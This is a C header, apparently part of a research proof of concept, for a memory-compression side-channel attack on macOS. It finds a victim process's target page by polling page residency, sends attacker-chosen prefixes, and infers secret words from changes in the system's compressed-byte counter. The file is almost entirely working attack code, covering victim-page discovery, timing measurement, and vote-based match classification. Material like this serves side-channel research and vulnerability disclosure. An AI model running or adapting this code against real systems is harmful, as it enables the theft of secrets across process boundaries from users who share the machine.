#ifndef ATTACK_H
#define ATTACK_H

#include <assert.h>
#include <stdint.h>
#include <sys/types.h>
#include <libproc.h>
#include <sys/proc_info.h>

#include "wkdm/wkdm.h"
#include "common.h"
#include "pressure.h"
#include "protocol.h"

/* Stage 1 multi-slot: 16 candidates per group test. */
#define ATTACK_MULTI_K 16

#define ATTACK_PRESSURE_MARGIN_MB 25
#define ATTACK_CHURN_WORKERS 2
#define ATTACK_ATTACKER_CORE_TAG 1
#define ATTACK_CHURN_CORE_TAG_BASE 2
/* Fraction of each worker region kept resident before cycling pages out. */
#define ATTACK_CHURN_WINDOW_PCT 93

/* classify_prefix decision threshold on (match_votes - nomatch_votes).
 * 0 means: first observed vote decides.
 */
#define ATTACK_CLASSIFY_MARGIN 0

/* classify_prefix return values */
#define CLASSIFY_UNKNOWN (-1)
#define CLASSIFY_NOMATCH 0
#define CLASSIFY_MATCH 1

#define ATTACK_MAX_CANDIDATE_REGIONS 64
#define ATTACK_FIND_ATTEMPTS 8
#define ATTACK_FIND_TIMEOUT_S 20.0
#define ATTACK_STAGE1_PROBE_LOW_BITS 0x1u

#define ATTACK_DEFAULT_RETRIES 20

#define ATTACK_MEAS_TIMEOUT_NS (2ULL * 1000000000ULL)

typedef struct {
  int sock_fd;
  pid_t victim_pid;
  uint64_t victim_addr;
} attack_ctx_t;

typedef struct {
  int candidates_tested;
  double calibration_s;   /* time in find_filler */
  double elapsed_s;       /* search time only, excludes calibration */
} attack_stats_t;

typedef struct {
  wkdm_packet_counts_t counts;  /* filler composition; wkdm_total_packets(&counts) = length in words */
  int match_delta;
  int nomatch_delta;            /* match_delta == nomatch_delta - 64 by construction */
} calibration_t;

typedef struct {
  int found;
  uint32_t recovered_upper;
  int recovered_bit9;
  attack_stats_t stats;
} stage1_result_t;

typedef struct {
  int found;
  uint32_t recovered_word;
  attack_stats_t stats;
  calibration_t calibration;
} stage2_result_t;

/* 1 = resident, 0 = not resident, -1 = proc_pidinfo failed. */
static inline int page_resident(pid_t pid, uint64_t addr) {
  struct proc_regioninfo region_info;
  int ret = proc_pidinfo(pid, PROC_PIDREGIONINFO, addr, &region_info, sizeof(region_info));
  if (ret <= 0) return -1;
  return region_info.pri_pages_resident > 0 ? 1 : 0;
}

static inline void wait_regions_not_resident(pid_t victim_pid, const uint64_t* regions, int region_count,
                                             uint64_t timeout_ns) {
  uint64_t deadline = now_ns() + timeout_ns;
  do {
    int i;
    for (i = 0; i < region_count; i++)
      if (page_resident(victim_pid, regions[i]) == 1) break;
    if (i == region_count) return;  /* none resident */
  } while (now_ns() < deadline);
}

/*
 * Identify the victim's target page among its anonymous writable regions.
 *
 * Enumerates the victim's VM regions via proc_pidinfo, then runs repeated
 * evict-and-check rounds: wait for candidate pages to leave residency,
 * send a prefix to trigger a page write, and score which region becomes
 * resident. Returns the address of the highest-scoring unique region.
 */
static inline __attribute__((unused)) uint64_t find_victim_page(int sock_fd, pid_t victim_pid,
                                                                double timeout_s, int attempts) {
  uint64_t regions[ATTACK_MAX_CANDIDATE_REGIONS];
  int region_count = 0;

  for (uint64_t addr = 0; region_count < ATTACK_MAX_CANDIDATE_REGIONS;) {
    struct proc_regionwithpathinfo rwpi;

    if (proc_pidinfo(victim_pid, PROC_PIDREGIONPATHINFO, addr, &rwpi, sizeof(rwpi)) <= 0) {
      break;
    }

    const struct proc_regioninfo* ri = &rwpi.prp_prinfo;
    if (rwpi.prp_vip.vip_path[0] == '\0' && (ri->pri_protection & VM_PROT_WRITE) && ri->pri_size == PAGE_SZ) {
      regions[region_count++] = ri->pri_address;
    }

    addr = ri->pri_address + ri->pri_size;
  }

  LOG_INFO("Found %d anonymous writable regions\n", region_count);

  int scores[ATTACK_MAX_CANDIDATE_REGIONS];
  int transition_scores[ATTACK_MAX_CANDIDATE_REGIONS];
  memset(scores, 0, sizeof(scores));
  memset(transition_scores, 0, sizeof(transition_scores));

  uint64_t per_attempt_timeout_ns = (uint64_t)((timeout_s * 1e9) / (double)attempts);

  for (int attempt = 0; attempt < attempts; attempt++) {
    wait_regions_not_resident(victim_pid, regions, region_count, per_attempt_timeout_ns);

    int pre_resident[ATTACK_MAX_CANDIDATE_REGIONS];
    for (int i = 0; i < region_count; i++) {
      pre_resident[i] = page_resident(victim_pid, regions[i]) == 1;
    }

    uint32_t trigger = 0;
    if (attacker_send_prefix(sock_fd, &trigger, 1) < 0) {
      return 0;
    }

    int best_index = -1;
    int tied_best = 0;
    int hits = 0;
    int new_hits = 0;
    for (int i = 0; i < region_count; i++) {
      int resident_now = page_resident(victim_pid, regions[i]);
      if (resident_now == 1) {
        scores[i]++;
        hits++;
      }

      if (pre_resident[i] == 0 && resident_now == 1) {
        transition_scores[i]++;
        new_hits++;
      }
    }

    int* active_scores = new_hits > 0 ? transition_scores : scores;
    for (int i = 0; i < region_count; i++) {
      if (best_index < 0 || active_scores[i] > active_scores[best_index]) {
        best_index = i;
        tied_best = 0;
      } else if (active_scores[i] == active_scores[best_index]) {
        tied_best = 1;
      }
    }
    int best_score = (best_index >= 0) ? active_scores[best_index] : 0;

    LOG_PROGRESS("Attempt %d/%d: %d resident regions, %d new-touch regions, best %s score=%d%s\n", attempt + 1,
                  attempts, hits, new_hits, new_hits > 0 ? "transition" : "resident", best_score,
                  tied_best ? " (tie)" : "");

    if (best_index >= 0 && best_score > 0 && !tied_best) {
      LOG_INFO("Victim page: 0x%llx (region %d/%d, score=%d/%d)\n", (unsigned long long)regions[best_index],
                   best_index, region_count, best_score, attempts);
      return regions[best_index];
    }
  }

  LOG_ERROR("FATAL: could not identify a unique victim page after %d attempts\n", attempts);
  return 0;
}

/*
 * Send a prefix and return the compressor-counter delta at the moment the
 * victim page leaves residency. Returns 0 on timeout or send failure.
 *
 * Snapshots the counter *before* the send so no compression event can slip
 * through a pre-send race. Within the polling window, cb_prev is advanced on
 * every observed increment so that a churn worker's compression event and
 * the victim's own event are resolved as separate deltas rather than one
 * combined jump. No filtering — the caller decides what a usable delta is.
 */
static inline __attribute__((unused)) int64_t send_and_measure(const attack_ctx_t* ctx, const uint32_t* prefix,
                                                               int prefix_len, uint64_t timeout_ns) {
  uint64_t cb_prev = get_compressed_bytes();
  if (attacker_send_prefix(ctx->sock_fd, prefix, (uint16_t)prefix_len) < 0) {
    return 0;
  }
  uint64_t deadline = now_ns() + timeout_ns;

  while (now_ns() < deadline) {
    uint64_t cb_now = get_compressed_bytes();
    int64_t delta = (int64_t)(cb_now - cb_prev);
    if (delta != 0) {
      if (page_resident(ctx->victim_pid, ctx->victim_addr) == 0) {
        return delta;
      }
      cb_prev = cb_now;
    }
  }
  return 0;
}

/*
 * Classify a candidate prefix as MATCH, NOMATCH, or UNKNOWN.
 *
 * Each round sends [filler | payload] and measures the victim's compression
 * event. Deltas that don't match either calibrated class (batched churn, etc.)
 * count as abstentions. Returns early once one side leads by
 * `decision_margin` votes.
 */
static inline __attribute__((unused)) int classify_prefix(const attack_ctx_t* ctx, const uint32_t* filler,
                                                          int filler_words, const uint32_t* payload, int payload_words,
                                                          int retries, int match_delta, int nomatch_delta,
                                                          int decision_margin) {
  int match_votes = 0;
  int nomatch_votes = 0;
  int required_lead = decision_margin + (decision_margin == 0);

  uint32_t prefix[VICTIM_POS];
  int prefix_len = filler_words + payload_words;
  assert(prefix_len <= VICTIM_POS);

  memcpy(prefix, filler, (size_t)filler_words * sizeof(uint32_t));
  memcpy(prefix + filler_words, payload, (size_t)payload_words * sizeof(uint32_t));

  for (int r = 0; r < retries; r++) {
    int64_t observed_delta = send_and_measure(ctx, prefix, prefix_len, ATTACK_MEAS_TIMEOUT_NS);
    if (observed_delta == match_delta) {
      match_votes++;
    } else if (observed_delta == nomatch_delta) {
      nomatch_votes++;
    }

    if (match_votes >= nomatch_votes + required_lead) {
      return CLASSIFY_MATCH;
    }
    if (nomatch_votes >= match_votes + required_lead) {
      return CLASSIFY_NOMATCH;
    }
  }

  return CLASSIFY_UNKNOWN;
}

/* Stages */
int run_stage1(const attack_ctx_t* ctx, int retries, int decision_margin, uint32_t scan_lo_upper22,
               uint32_t scan_hi_upper22, stage1_result_t* result);
int run_stage2(const attack_ctx_t* ctx, int retries, int decision_margin, uint32_t recovered_upper,
               int recovered_bit9, stage2_result_t* result);

#endif /* ATTACK_H */
